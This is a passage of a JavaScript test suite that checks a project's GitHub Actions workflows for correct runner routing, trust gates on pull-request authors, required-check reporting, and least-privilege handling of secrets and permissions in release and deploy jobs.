	['the iPhone job whatever the first job said', runsOn('iphone', line => line.replace(" && needs.changes.outputs.runner == 'iphone'", '')), /^the job iphone runs on 'pi2-mini', not 'xcode-27', with .*runner=null/],
	['the protocol test when the App job was given the runner', runsOn('relay-protocol', line => line.replace("== 'relay'", "== 'app'")), /^app and relay-protocol all go to the owner's runner, with /],
	['the protocol test by the other variable', runsOn('relay-protocol', line => line.replace("vars.CI_MAC_RUNNER_MORE != ''", "vars.CI_MAC_RUNNER != ''")), /^the job relay-protocol runs on 'macos-26', not 'pi2-mini', with .*CI_MAC_RUNNER='' CI_MAC_RUNNER_MORE='pi2-mini'/],
	['the App job by the iPhone job\'s variable', runsOn('app', line => line.replace(/vars\.CI_MAC_RUNNER\b(?!_)/g, 'vars.CI_MAC_RUNNER_MORE')), /^the job app runs on 'macos-26', not 'pi2-mini', with .*CI_MAC_RUNNER='pi2-mini' CI_MAC_RUNNER_MORE=''/],
	['the iPhone job as the variable alone said, before #1235', runsOn('iphone', () => "    runs-on: \"${{ vars.CI_MAC_RUNNER_MORE != '' && github.event_name == 'pull_request' && github.event.pull_request.head.repo.full_name == github.repository && github.event.pull_request.user.login == github.repository_owner && github.actor == github.repository_owner && vars.CI_MAC_RUNNER_MORE || 'xcode-27' }}\""), /^the job iphone runs on 'pi2-mini', not 'xcode-27'/],
	['a runs-on that reads another name', runsOn('engine', line => line.replace("github.run_attempt == '1'", "github.head_ref != ''")), /^the job engine's runs-on: a name this test does not know: github\.head_ref/],
	['the step that asks without the actor', text => text.replace(/^( {10}github\.event\.pull_request\.user\.login == github\.repository_owner) && github\.actor == github\.repository_owner \}\}$/m, '$1 }}'), /^the step that asks about the runner runs with .*actor='someone'/],
	['a new job that reads a variable for its runner', text => `${text.replace(/\n*$/, '')}\n  extra:\n    runs-on: "\${{ vars.CI_MAC_RUNNER || 'macos-26' }}"\n    timeout-minutes: 5\n    steps:\n      - run: true\n`, /^the job extra's runs-on reads a variable, and the job is not on ROUTED/],
]) {
	test(`ci.yml's routing, planted: ${what} (#1235)`, () => {
		const original = read('ci.yml');
		const text = change(original);
		assert.notEqual(text, original, 'the plant no longer applies');
		const found = routingFaults(text);
		assert.ok(found.some(fault => expect.test(fault)), found.join('\n') || 'nothing');
	});
}

// #1486: read the actual plan, job/step conditions, outputs and reporters. No test runs a build or talks to GitHub.
const CI_PARTS = [
	{ part: 'app', work: 'app', check: 'App (build)', standalone: 'App (standalone)', notNeeded: 'relay-only' },
	{ part: 'relay', work: 'relay-protocol', check: 'Relay (protocol test)', standalone: 'Relay protocol (standalone)', notNeeded: 'app-only' },
];
const ciJobs = () => jobs(read('ci.yml'));
function ciScalar(text, indent, key) {
	const found = new RegExp(`^ {${indent}}${key}: *(.*)$`, 'm').exec(text);
	assert.ok(found, `missing ${key} at indent ${indent}`);
	if (found[1] !== '>-') return found[1];
	const lines = text.slice(found.index + found[0].length + 1).split('\n');
	const end = lines.findIndex(line => !line.startsWith(' '.repeat(indent + 2)));
	return lines.slice(0, end < 0 ? lines.length : end).map(line => line.trim()).join(' ');
}
function ciEval(scalar, context) {
	const expression = scalar.replace(/^\$\{\{ | \}\}$/g, '').replace(/\b(always|cancelled)\(\)/g, '$1');
	return evaluate(expression, { always: true, cancelled: false, ...context });
}
const jobCondition = (j, context) => ciEval(ciScalar(j.text, 4, 'if'), context);
const eventContext = event => ({ 'github.event_name': event });
const planContext = (plan, status = 'success') => ({
	'needs.changes.outputs.app_relay_plan': plan, 'needs.changes.result': status,
});
function ciPlan(all, event, app, relay, runner, filesStatus = 'success', runnerStatus = 'success') {
	return ciEval(ciScalar(all.get('changes').text, 6, 'app_relay_plan'), {
		...eventContext(event), 'steps.files.outputs.app': app, 'steps.files.outputs.relay': relay,
		'steps.runner.outputs.runner': runner, 'steps.files.outcome': filesStatus, 'steps.runner.outcome': runnerStatus,
	});
}

test('ci.yml: the first job selects exactly one App/Relay shape, including fail-open routing (#1486)', () => {
	const all = ciJobs();
	const pair = all.get('app-relay');
	assert.ok(pair, 'no hosted App/Relay job');
	assert.deepEqual(pair.needs, ['changes']);
	assert.equal(ciScalar(pair.text, 4, 'name'), 'App + Relay (hosted)');
	assert.equal(ciScalar(pair.text, 4, 'runs-on'), 'macos-26');
	const timeout = j => Number(ciScalar(j.text, 4, 'timeout-minutes'));
	assert.ok(timeout(pair) >= timeout(all.get('app')) + timeout(all.get('relay-protocol')));
	for (const event of ['pull_request', 'push', 'other']) {
		for (const { part, work, check, standalone } of CI_PARTS) {
			const producer = all.get(work);
			const reporter = all.get(`${part}-result`);
			assert.ok(reporter, `missing ${check} reporter`);
			const name = j => ciEval(ciScalar(j.text, 4, 'name'), eventContext(event));
			assert.equal(name(producer), event === 'pull_request' ? standalone : check);
			assert.equal(name(reporter) === check, event === 'pull_request');
			assert.equal(jobCondition(reporter, { ...eventContext(event), cancelled: true }), event === 'pull_request');
		}
		for (const app of ['true', 'false', '']) for (const relay of ['true', 'false', '']) {
			for (const runner of ['', 'app', 'relay', 'engine', 'iphone']) {
				const plan = ciPlan(all, event, app, relay, runner);
				const both = app === 'true' && relay === 'true';
				const paired = both && event === 'pull_request' && runner !== 'app' && runner !== 'relay';
				const expected = !app || !relay ? '' : paired ? 'pair' : both ? 'separate'
					: app === 'true' ? 'app-only' : relay === 'true' ? 'relay-only' : 'neither';
				const label = `${event} app=${app} relay=${relay} runner=${runner}`;
				assert.equal(plan, expected, label);
				const context = { ...eventContext(event), ...planContext(plan) };
				assert.equal(jobCondition(pair, context), paired, label);
				assert.equal(jobCondition(all.get('app'), context), !plan || (!paired && app === 'true'), label);
				assert.equal(jobCondition(all.get('relay-protocol'), context), !plan || (!paired && relay === 'true'), label);
			}
		}
	}
	for (const status of ['failure', 'cancelled', 'skipped', 'timed_out']) {
		assert.equal(ciPlan(all, 'pull_request', 'true', 'true', '', status), '');
		assert.equal(ciPlan(all, 'pull_request', 'true', 'true', '', 'success', status), '');
		for (const plan of ['', 'pair', 'neither']) {
			const context = { ...eventContext('pull_request'), ...planContext(plan, status) };
			assert.equal(jobCondition(pair, context), false);
			for (const { work } of CI_PARTS) assert.equal(jobCondition(all.get(work), context), true);
		}
	}
});

const hostedCISteps = j => steps(j).map(s => s.split('\n').filter(line => !/^ {0,6}#/.test(line)).join('\n').trimEnd());
function ciStatusStep(job, id, shell = null) {
	const matches = runScripts(job, 'ci.yml').steps.filter(s => id ? s.key('id')?.value === id : true);
	assert.equal(matches.length, 1, id ?? 'one result step');
	const [step] = matches;
	assert.equal(step.key('continue-on-error'), null);
	assert.equal(step.key('shell')?.value ?? null, shell, `${id ?? 'result step'} shell`);
	assert.ok(step.code);
	return step;
}
function ciRunStep(step, names, context) {
	const env = Object.fromEntries(names.map(name => [name, String(ciEval(ciScalar(step.text, 10, name), context) ?? '')]));
	const run = spawnSync('/bin/bash', ['-e', '-c', step.code], { env, encoding: 'utf8' });
	assert.ifError(run.error);
	assert.equal(run.signal, null);
	return run;
}

test('ci.yml: hosted copies match step for step; Relay still runs after an App failure (#1486)', () => {
	const all = ciJobs();
	const pair = all.get('app-relay');
	assert.ok(pair, 'no hosted App/Relay job');
	// This comparison assumes the jobs inherit the same workflow context. Allow only the job keys that control
	// scheduling, display and result handoff; execution settings (env, defaults, services, etc.) must not drift.
	const allowed = new Set(['name', 'needs', 'if', 'runs-on', 'timeout-minutes', 'concurrency', 'outputs', 'steps']);
	for (const id of ['app', 'relay-protocol', 'app-relay']) {
		const keys = structuralLines(all.get(id).text).flatMap(({ line }) => /^ {4}([\w-]+):/.exec(line)?.[1] ?? []);
		const executionKeys = keys.filter(key => !allowed.has(key));
		assert.deepEqual(executionKeys, [], `${id}: job-level settings break hosted step parity: ${executionKeys.join(', ')}`);
	}
	const standalone = id => hostedCISteps(all.get(id)).filter(s => !/^ {8}if: (?:always\(\) && )?runner\.environment == 'self-hosted'$/m.test(s));
	const paired = hostedCISteps(pair);
	const app = standalone('app');
	const relay = standalone('relay-protocol');
	assert.equal(paired.length, app.length + relay.length + 2);
	const strip = (step, key, line) => {
		const found = new RegExp(`^ {8}${key}: (.*)\\n`, 'm');
		assert.equal(found.exec(step)?.[1], line);
		return step.replace(found, '');
	};
	const appCopy = paired.slice(0, app.length);
	assert.match(appCopy.at(-1), /^ {6}- name: Build RemoteKit for iOS$/m);
	appCopy[appCopy.length - 1] = strip(appCopy.at(-1), 'id', 'app-ios');
	assert.deepEqual(appCopy, app);
	for (const step of app) assert.doesNotMatch(step, /^ {8}(?:if|continue-on-error):/m);
	const ids = ['relay-checkout', 'relay-node', 'relay-install', 'relay-build', 'relay-client', 'relay-sealed', 'relay-engine', 'relay-helper-build', 'relay-remote'];
	assert.equal(relay.length, ids.length);
	for (let i = 0; i < relay.length; i++) {
		let step = strip(paired[app.length + i], 'id', ids[i]);
		const gate = i > 0 && i < 5 ? ` && steps.${ids[i - 1]}.outcome == 'success'` : '';
		if (i < 5) step = strip(step, 'if', `\${{ !cancelled()${gate} }}`);
		assert.equal(step, relay[i]);
		assert.doesNotMatch(step, /^ {8}continue-on-error:/m);
	}
	for (const [output, step] of [['app', 'app-ios'], ['relay', 'relay-verdict'], ['verdict', 'pair-verdict']]) {
		assert.equal(ciScalar(pair.text, 6, output), `\${{ steps.${step}.outcome }}`);
	}
	const relayVerdict = ciStatusStep(pair, 'relay-verdict');
	const pairVerdict = ciStatusStep(pair, 'pair-verdict');
	for (const step of [relayVerdict, pairVerdict]) assert.equal(step.key('if')?.value, '${{ !cancelled() }}');
	const outcomes = Object.fromEntries(ids.slice(4).map(id => [`steps.${id}.outcome`, 'success']));
	assert.equal(ciRunStep(relayVerdict, ['PASSED'], outcomes).status, 0);
	for (const key of Object.keys(outcomes)) for (const bad of ['failure', 'cancelled', 'skipped', '']) {
		assert.equal(ciRunStep(relayVerdict, ['PASSED'], { ...outcomes, [key]: bad }).status, 1, `${key} ${bad}`);
	}
	for (const a of ['success', 'failure', 'skipped', '']) for (const r of ['success', 'failure', 'skipped', '']) {
		const run = ciRunStep(pairVerdict, ['APP', 'RELAY'], { 'steps.app-ios.outcome': a, 'steps.relay-verdict.outcome': r });
		assert.equal(run.status, a === 'success' && r === 'success' ? 0 : 1, `${a} / ${r}`);
	}
});

for (const { part, work, check, notNeeded } of CI_PARTS) test(`ci.yml: ${check} fails closed on the selected source in every attempt (#1486)`, () => {
	const job = ciJobs().get(`${part}-result`);
	assert.ok(job, `no reporter for ${check}`);
	// Evaluating the expression alone misses GitHub's implicit success() when the status function is gone.
	assert.match(ciScalar(job.text, 4, 'if'), /^(?:\$\{\{\s*)?always\(\)\s*&&/, `${check}: missing always() in the job condition; GitHub could skip this required check`);
	assert.deepEqual(job.needs, ['changes', work, 'app-relay']);
	assert.equal(ciScalar(job.text, 4, 'runs-on'), 'ubuntu-latest');
	assert.doesNotMatch(job.code, /^ {4}continue-on-error:/m);
	const step = ciStatusStep(job);
	assert.equal(step.key('if')?.value, 'always()');
	const probe = (label, { plan, classifier = 'success', separate = '', paired = '', verdict = '', result = '' }, expected, marker) => {
		const run = ciRunStep(step, ['PAIRED', 'NOT_NEEDED', 'STANDALONE_RESULT', 'PAIRED_RESULT', 'PAIRED_VERDICT', 'PART_RESULT'], {
			...planContext(plan, classifier), [`needs.${work}.result`]: separate,
			'needs.app-relay.result': paired, 'needs.app-relay.outputs.verdict': verdict, [`needs.app-relay.outputs.${part}`]: result,
		});
		assert.equal(run.status, expected, `${label}: ${run.stdout}${run.stderr}`);
		if (marker) assert.equal(run.stdout.trim(), `::error::CI result source: ${marker}`, label);
	};
	for (const state of ['success', 'failure', 'cancelled', 'timed_out', 'skipped', '']) {
		// A passing result from the other shape is present in every case: it must not affect the decision.
		probe(`standalone ${state}`, { plan: 'separate', separate: state, paired: 'success', verdict: 'success', result: 'success' }, state === 'success' ? 0 : 1);
		probe(`paired job ${state}`, { plan: 'pair', separate: 'success', paired: state, verdict: state === 'failure' ? 'success' : state, result: 'success' }, state === 'success' ? 0 : 1);
		probe(`paired part ${state}`, { plan: 'pair', separate: 'success', paired: 'failure', verdict: 'failure', result: state }, state === 'success' ? 0 : 1);
		for (const plan of [notNeeded, 'neither']) probe(`not needed ${state}`, { plan, separate: state }, 0);
	}
	probe('paired missing verdict', { plan: 'pair', paired: 'success', result: 'success' }, 1);
	probe('paired missing per-part result', { plan: 'pair', paired: 'success', verdict: 'success' }, 1);
	probe('unacquired standalone producer', { plan: 'separate', separate: 'cancelled' }, 1, `${work} (cancelled)`);
	probe('unacquired shared producer', { plan: 'pair', paired: 'cancelled' }, 1, 'app-relay (cancelled)');
	const passPair = { plan: 'pair', paired: 'success', verdict: 'success', result: 'success', separate: 'failure' };
	const passSeparate = { plan: 'separate', separate: 'success', paired: 'failure' };
	const lostPlan = { plan: '', classifier: 'failure', separate: 'failure', paired: 'success', verdict: 'success', result: 'success' };
	for (const [label, first, second, statuses] of [
		['reuse paired plan', { plan: 'pair', paired: 'cancelled', separate: 'success' }, passPair, [1, 0]],
		['reuse separate plan', { plan: 'separate', separate: 'failure' }, passSeparate, [1, 0]],
		['recompute separate to pair with stale standalone success', passSeparate, { plan: 'pair', separate: 'success', paired: 'skipped' }, [0, 1]],
		['recompute pair to separate with stale paired success', passPair, { ...passPair, plan: 'separate', separate: 'skipped' }, [0, 1]],
		['classifier fails twice', lostPlan, { ...lostPlan, separate: 'success' }, [1, 0]],
	]) {
		probe(`${label}: first`, first, statuses[0]);
		probe(`${label}: retry`, second, statuses[1]);
	}
	for (const classifier of ['failure', 'cancelled', 'skipped', '']) {
		for (const plan of ['', 'pair', 'neither']) {
			probe('invalid classifier cannot skip or pair', { ...passPair, plan, classifier, separate: 'skipped' }, 1);
			probe('invalid classifier uses a successful standalone', { ...passPair, plan, classifier, separate: 'success' }, 0);
		}
	}
});

const secondRoute = 'engine-second-route';
const planKey = 'needs.changes.outputs.engine_second';
const routeResult = 'needs.engine-second-route.result';
const routeFree = 'needs.engine-second-route.outputs.free';
const secondContext = {
	'github.event_name': 'pull_request', 'github.repository': 'owner/pi2', 'github.repository_owner': 'owner',
	'github.event.pull_request.head.repo.full_name': 'owner/pi2', 'github.event.pull_request.user.login': 'owner',
	'github.actor': 'owner', 'github.run_attempt': '1', 'vars.CI_MAC_RUNNER': 'pi2-mini',
	'vars.CI_MAC_RUNNER_MORE': 'pi2-mini', 'vars.CI_MAC_RUNNER_SECOND': 'true',
	'needs.changes.result': 'success', 'needs.changes.outputs.engine': 'true', [planKey]: 'iphone',
	'needs.changes.outputs.runner': 'iphone', [routeResult]: 'success', [routeFree]: 'true',
};
const engineOn = (job, c) => ciEval(ciScalar(job.text, 4, 'runs-on').slice(1, -1), c);
function secondProbe(step, env, answer = '') {
	// GitHub enables pipefail for explicit bash, not for the default Linux shell.
	const flags = step.key('shell')?.value === 'bash' ? ['--noprofile', '--norc', '-eo', 'pipefail'] : ['-e'];
	const curl = 'curl() { IFS= read -r config; printf "%s" "$ANSWER"; return "${CURL_STATUS:-0}"; }\n';
	const dir = mkdtempSync(join(tmpdir(), 'engine-probe-'));
	try {
		const output = join(dir, 'output');
		writeFileSync(output, '');
		const run = spawnSync('/bin/bash', [...flags, '-c', curl + step.code], {
			env: { PATH: process.env.PATH, GITHUB_OUTPUT: output, ANSWER: answer, ...env }, encoding: 'utf8', timeout: 3000,
		});
		assert.ifError(run.error);
		assert.equal(run.status, 0, run.stderr);
		return readFileSync(output, 'utf8').trim();
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
}

test('Engine continuation: opt-in only, one actual producer with the required name, no new ordinary dependency', () => {
	const all = ciJobs();
	const ordinary = all.get('engine');
	const next = all.get('engine-second');
	assert.deepEqual(ordinary.needs, ['changes'], 'ordinary Engine must not wait for routing or macOS siblings');
	assert.deepEqual(next.needs, ['changes', secondRoute]);
	assert.deepEqual(all.get(secondRoute).needs, ['changes']);
	assert.equal(ciScalar(next.text, 8, 'working-directory'), ciScalar(ordinary.text, 8, 'working-directory'));
	const engineSteps = j => hostedCISteps(j).map(s => s.replace(/^\s*#.*\n/gm, ''));
	assert.deepEqual(engineSteps(next), engineSteps(ordinary), 'same Engine work and mini cleanup');
	const step = ciStatusStep(all.get('changes'), 'engine-second');
	assert.equal(ciScalar(all.get('changes').text, 6, 'engine_second'), '${{ steps.engine-second.outputs.primary }}');
	for (const sw of ['', 'no', 'TRUE', 'true']) for (const primary of ['', 'engine', 'app', 'iphone', 'relay', 'other']) {
		for (const [needed, label, more] of [['true', 'pi2-mini', 'pi2-mini'], ['false', 'pi2-mini', 'pi2-mini'],
			['', 'pi2-mini', 'pi2-mini'], ['true', '', 'pi2-mini'], ['true', 'pi2-mini', 'other']]) {
			const runs = ciEval(ciScalar(step.text, 8, 'if'), { 'vars.CI_MAC_RUNNER_SECOND': sw,
				'steps.runner.outputs.runner': primary, 'steps.files.outputs.engine': needed });
			assert.equal(runs, sw.toLowerCase() === 'true' && primary !== '' && primary !== 'engine' && needed !== 'false', 'skip opt-in step on the ordinary path');
			const result = runs ? secondProbe(step, { SECOND: sw, PRIMARY: primary, ENGINE: needed, RUNNER_LABEL: label, MORE_LABEL: more }) : '';
			const delayed = sw === 'true' && needed !== 'false' && label === 'pi2-mini' &&
				(primary === 'app' || (more === label && ['iphone', 'relay'].includes(primary)));
			assert.equal(result, delayed ? `primary=${primary}` : '', `switch=${sw}, primary=${primary}, needed=${needed}, labels=${label}/${more}`);
			const c = { ...secondContext, [planKey]: delayed ? primary : '', 'needs.changes.outputs.runner': primary,
				'needs.changes.outputs.engine': needed, 'vars.CI_MAC_RUNNER': label, 'vars.CI_MAC_RUNNER_MORE': more, 'vars.CI_MAC_RUNNER_SECOND': sw };
			const names = [ordinary, next].map(j => ciEval(ciScalar(j.text, 4, 'name'), c));
			assert.deepEqual(names.map(n => n === 'Engine (type-check and tests)'), [!delayed, delayed], 'exactly one required name');
			assert.deepEqual([ordinary, next].map(j => jobCondition(j, c)), [needed !== 'false' && !delayed, delayed], 'exactly one needed producer');
			assert.equal(jobCondition(all.get(secondRoute), c), delayed, 'no route job without an eligible primary');
			if (!delayed) assert.equal(engineOn(ordinary, c), primary === 'engine' && label ? label : 'macos-26', 'switch off preserves ordinary routing');
		}
	}
	const failed = { ...secondContext, 'needs.changes.result': 'failure', 'needs.changes.outputs.engine': '' };
	assert.ok(jobCondition(ordinary, failed), 'unreadable plan still runs ordinary Engine');
	assert.equal(jobCondition(next, failed), false);
});

test('Engine reports exactly one required check even when its tests are not needed (#1486)', () => {
	const all = ciJobs();
	const required = 'Engine (type-check and tests)';
	const candidates = [...all].filter(([, job]) => /^ {4}name:/m.test(job.text))
		.map(([id, job]) => [id, job, ciScalar(job.text, 4, 'name')]).filter(([, , name]) => name.includes(required));
	for (const [needed, plan, expected] of [
		['false', '', 'engine-not-needed'], ['true', '', 'engine'], ['true', 'iphone', 'engine-second'],
	]) {
		const c = { ...secondContext, 'needs.changes.outputs.engine': needed, [planKey]: plan };
		const reported = candidates.filter(([, job, name]) => {
			// GitHub shows the raw name for a skipped job; even a skipped literal name would count here.
			return (name.startsWith('${{') && jobCondition(job, c) ? ciEval(name, c) : name) === required;
		});
		assert.deepEqual(reported.map(([id]) => id), [expected], `required check for ${expected}`);
	}
	const fallback = all.get('engine-not-needed');
	const gate = "needs.changes.result == 'success' && needs.changes.outputs.engine == 'false'";
	assert.deepEqual(fallback.needs, ['changes']);
	assert.equal(ciScalar(fallback.text, 4, 'if'), `\${{ ${gate} }}`);
	assert.equal(ciScalar(fallback.text, 4, 'name'), `\${{ ${gate} && '${required}' || 'Engine (skip check, not selected)' }}`);
	assert.equal(ciScalar(fallback.text, 4, 'runs-on'), 'ubuntu-latest');
	assert.equal(ciScalar(fallback.text, 4, 'permissions'), '{}');
	assert.equal(ciScalar(fallback.text, 4, 'timeout-minutes'), '2');
	assert.deepEqual(hostedCISteps(fallback).map(step => step.trim()), ['- run: echo "Engine type-check and tests are not needed for this change."']);
});

test('Engine continuation: one scheduled producer carries the required name after a skipped or cancelled plan, on main, and on retry', () => {
	const all = ciJobs();
	const producers = ['engine', 'engine-second'].map(id => [id, all.get(id)]);
	for (const [label, overrides, expected] of [
		['changes skipped', { 'needs.changes.result': 'skipped' }, 'engine'],
		['changes cancelled, workflow still live', { 'needs.changes.result': 'cancelled' }, 'engine'],
		['push to main', { 'github.event_name': 'push', 'github.ref': 'refs/heads/main',
			'github.event.pull_request.head.repo.full_name': null, 'github.event.pull_request.user.login': null,
			[planKey]: '', 'needs.changes.outputs.runner': '' }, 'engine'],
		['attempt 2 reuses continuation plan and free result', { 'github.run_attempt': '2' }, 'engine-second'],
	]) {
		const c = { ...secondContext, ...overrides };
		const named = producers.filter(([, j]) => ciEval(ciScalar(j.text, 4, 'name'), c) === 'Engine (type-check and tests)');
		const scheduled = producers.filter(([, j]) => jobCondition(j, c));
		assert.deepEqual(named.map(([id]) => id), [expected], `${label}: required name`);
		assert.deepEqual(scheduled.map(([id]) => id), [expected], `${label}: scheduled producer`);
		assert.equal(engineOn(all.get(expected), c), 'macos-26', `${label}: runs on hosted`);
	}
});

test('Engine continuation: every trust gate and attempt limit applies to the probe and mini allocation', () => {
	const all = ciJobs();
	const route = all.get(secondRoute);
	const next = all.get('engine-second');
	for (const [key, bad] of Object.entries({
		'github.event_name': 'push', 'github.event.pull_request.head.repo.full_name': 'fork/pi2',
		'github.event.pull_request.user.login': 'someone', 'github.actor': 'someone', 'github.run_attempt': '2',
		'vars.CI_MAC_RUNNER_SECOND': '', 'vars.CI_MAC_RUNNER': '',
	})) {
		const c = { ...secondContext, [key]: bad };
		assert.equal(jobCondition(route, c), false, `${key}: no probe`);
		assert.equal(engineOn(next, c), 'macos-26', `${key}: hosted despite carried free result`);
	}
	assert.equal(jobCondition(route, { ...secondContext, 'vars.CI_MAC_RUNNER_MORE': 'other' }), false, 'different primary label');
	assert.equal(engineOn(next, secondContext), 'pi2-mini');
	for (const state of ['failure', 'cancelled', 'skipped', '']) {
		const c = { ...secondContext, [routeResult]: state };
		assert.ok(jobCondition(next, c), `Engine still runs after route ${state}`);
		assert.equal(engineOn(next, c), 'macos-26', state);
	}
	assert.equal(engineOn(next, { ...secondContext, [routeFree]: '' }), 'macos-26', 'no free result');
});

test('Engine continuation: the exact primary must succeed on the mini and exactly one matching runner must be free', () => {
	const route = ciJobs().get(secondRoute);
	const primary = ciStatusStep(route, 'primary', 'bash');
	const free = ciStatusStep(route, 'free', 'bash');
	assert.equal(ciScalar(route.text, 6, 'free'), '${{ steps.free.outputs.free }}');
	assert.equal(free.key('if')?.value, "steps.primary.outputs.runner_id != ''", 'no status fetch without primary success');
	const completed = { name: 'App (standalone)', status: 'completed', conclusion: 'success', runner_name: 'pi2-mini', runner_id: 7 };
	const listing = jobs => JSON.stringify({ total_count: jobs.length, jobs });
	const primaryState = data => secondProbe(primary, { PRIMARY: 'app' }, data);
	assert.equal(primaryState(listing([completed])), 'runner_id=7');
	for (const [key, value] of [['conclusion', 'failure'], ['conclusion', 'cancelled'], ['conclusion', 'skipped'],
		['conclusion', null], ['runner_name', 'GitHub Actions'], ['runner_id', null], ['name', 'App (build)']]) {
		assert.equal(primaryState(listing([{ ...completed, [key]: value }])), '', `primary ${key}=${value}`);
	}
	assert.equal(primaryState(listing([completed, completed])), '', 'ambiguous primary');
	assert.equal(primaryState('invalid JSON'), '', 'unreadable primary');
	for (const [word, name] of [['iphone', 'iPhone app (tests and Release build)'], ['relay', 'Relay protocol (standalone)']]) {
		assert.equal(secondProbe(primary, { PRIMARY: word }, listing([completed, { ...completed, name }])), 'runner_id=7', word);
	}
	assert.equal(secondProbe(primary, { PRIMARY: 'app', CURL_STATUS: '28' }, listing([completed])), '', 'primary request timed out');
	assert.match(primary.code, /\/runs\/\$GITHUB_RUN_ID\/attempts\/\$GITHUB_RUN_ATTEMPT\/jobs\?/);
	const idle = { id: 7, status: 'online', busy: false, labels: [{ name: 'pi2-mini' }] };
	const states = runners => JSON.stringify({ total_count: runners.length, runners });
	const freeState = (data, token = 'fixture') => secondProbe(free,
		{ RUNNER_LABEL: 'pi2-mini', PRIMARY_RUNNER_ID: '7', CI_RUNNER_STATUS_TOKEN: token }, data);
	assert.equal(freeState(states([idle])), 'free=true');
	for (const [why, data] of Object.entries({ busy: states([{ ...idle, busy: true }]), offline: states([{ ...idle, status: 'offline' }]),
		duplicate: states([idle, { ...idle, id: 8, labels: [{ name: 'PI2-MINI' }] }]), different: states([{ ...idle, id: 8 }]), malformed: 'invalid JSON',
		truncated: JSON.stringify({ total_count: 101, runners: [idle] }), missing: states([{ ...idle, busy: null }]) })) {
		assert.equal(freeState(data), '', why);
	}
	assert.equal(freeState(states([idle]), ''), '', 'no status token');
	for (const status of ['18', '28']) {
		assert.equal(secondProbe(free, { RUNNER_LABEL: 'pi2-mini', PRIMARY_RUNNER_ID: '7',
			CI_RUNNER_STATUS_TOKEN: 'fixture', CURL_STATUS: status }, states([idle])), '', `curl exits ${status} after printing a passing answer`);
	}
});

test('Engine continuation: two status-fetch steps only; no checkout or PR code in the continuation decision', () => {
	const all = ciJobs();
	const route = all.get(secondRoute);
	assert.equal(ciScalar(route.text, 4, 'runs-on'), 'ubuntu-latest');
	assert.deepEqual(route.permissions, { actions: 'read' });
	assert.deepEqual([...all].flatMap(([id, j]) => steps(j).filter(namesSecrets).map(s => `${id}/${/id: ([\w-]+)/.exec(s)?.[1]}`)),
		['changes/runners', `${secondRoute}/free`]);
	assert.deepEqual(actionSteps(route), [], 'no checkout or action at all');
	assert.equal(steps(route).length, 2);
	for (const id of ['primary', 'free']) {
		const code = ciStatusStep(route, id, 'bash').code;
		const programs = readShell(code).filter(unit => !unit.data).flatMap(unit => commandsOf(unit.tokens))
			.map(cmd => cmd.words.find(w => !/^[A-Za-z_]\w*=/.test(w.text))?.text).filter(Boolean);
		for (const program of programs) assert.ok(['printf', 'curl', 'jq', 'exit', 'sleep'].includes(program), `${id}: unexpected program ${program}`);
	}
});

test('relay.yml: no deploying job runs unless the check of its environment passed first', () => {
	const relay = jobs(read('relay.yml'));
	const checks = [...relay].filter(([, j]) => /node scripts\/check-environment\.mjs "\$ENVIRONMENT"/.test(j.code)).map(([name]) => name);
	assert.equal(checks.length, 1, 'one job checks the environment');
	const check = relay.get(checks[0]);
	assert.equal(check.environment, null, 'the check names no environment, which would create it');
	assert.equal(check.secrets, false);
	assert.deepEqual(check.permissions, { actions: 'read', contents: 'read' });
	assert.match(check.code, /ENVIRONMENT:\s*relay-\$\{\{\s*inputs\.relay\s*\}\}/i);
	const deploying = [...relay].filter(([, j]) => j.environment);
	assert.deepEqual(deploying.map(([, j]) => j.environment).sort(), ['relay-development', 'relay-production']);
	for (const [name, j] of deploying) {
		assert.ok(j.needs.includes(checks[0]), `${name} does not wait for ${checks[0]}`);
		// The job's own condition must not run it whatever the jobs it needs did (always(), failure(), !cancelled()).
		assert.doesNotMatch(/^ {4}if:\s*(.+)$/m.exec(j.code)?.[1] ?? '', /always\(\)|failure\(\)|cancelled\(\)/i, name);
	}
	assert.match(read('relay.yml'), /^permissions:\s*\{\}\s*(#.*)?$/m);
});

// ---------------------------------------------------------------------------------------------------------------------
// release.yml. Each check is a function of a workflow's text and the scripts it runs, so that the faults planted below
// can be run through all of them.

const drafting = release => [...release].filter(([, j]) => /gh release create/.test(j.code)).map(([name]) => name);

/** The commands the step that removes the keys may run, by their names as written there (#1160). */
const REMOVAL_COMMANDS = ['security', 'rm', '[', 'echo', 'exit', 'true'];

/** The removal's check that the keys are gone, each line as written, without its indentation: held whole, so that
 * nothing can put it behind a condition that is never met (`if [ 1 = 2 ] && …`) or its `exit 1` behind one (#1186). A
 * change to it fails until it is changed here too, where a reviewer reads it. */
const REMOVAL_CHECK = [
	'if [ -e "$RUNNER_TEMP/signing.keychain-db" ] || [ -e "$RUNNER_TEMP/notary.p8" ] || [ -e "$RUNNER_TEMP/developer-id.p12" ]; then',
	'echo "::error::The signing keychain, the notary key or the certificate is still in RUNNER_TEMP: stopping before the packaged app starts."',
	'exit 1',
	'fi',
];

const RELEASE_CHECKS = {
	'the reader of the jobs finds them': ({ release, holdsKeys }) => {
		assert.deepEqual(holdsKeys.map(name => release.get(name).environment), holdsKeys.map(() => 'release'));
		assert.ok(holdsKeys.length > 0, 'no job holds the release secrets: the reader no longer finds them');
	},

	'the run gives its token nothing, and each job says what its own may do': ({ text, release }) => {
		assert.match(text, /^permissions:\s*\{\}\s*(#.*)?$/m);
		// Nor a secret to every job, through the workflow's own `env:` or anything else above the jobs.
		// Wherever the top-level keys stand, after the jobs too.
		assert.equal(namesSecrets(readJobs(text).outside), false, 'the workflow names a secret outside its jobs');
		for (const [name, j] of release) assert.ok(j.permissions, `${name} names no permissions of its own`);
	},

	'only the job that drafts can write, and it holds no key and runs nothing of the repository': ({ release, holdsKeys }) => {
		const writers = [...release].filter(([, j]) => Object.values(j.permissions ?? {}).includes('write')).map(([name]) => name);
		const drafts = drafting(release);
		assert.deepEqual(writers, drafts, 'the jobs whose token can write are not just the one that drafts');
		assert.equal(drafts.length, 1);
		const draft = release.get(drafts[0]);
		assert.equal(draft.permissions.contents, 'write');
		assert.deepEqual(Object.keys(draft.permissions).sort(), ['actions', 'contents'], 'the drafting job asks for more than it needs');
		assert.equal(draft.environment, null, 'the drafting job has an environment');
		assert.equal(draft.secrets, false, 'the drafting job is given a secret');
		// Nothing of the repository is checked out, so nothing a commit holds runs with that token.
		assert.doesNotMatch(draft.code, /actions\/checkout@|\.\/|\bnode\b|\bnpm\b|\bbash\b|\.sh\b/);
		for (const name of holdsKeys) {
			assert.deepEqual(Object.values(release.get(name).permissions ?? {}).filter(access => access !== 'read'), [], name);
		}
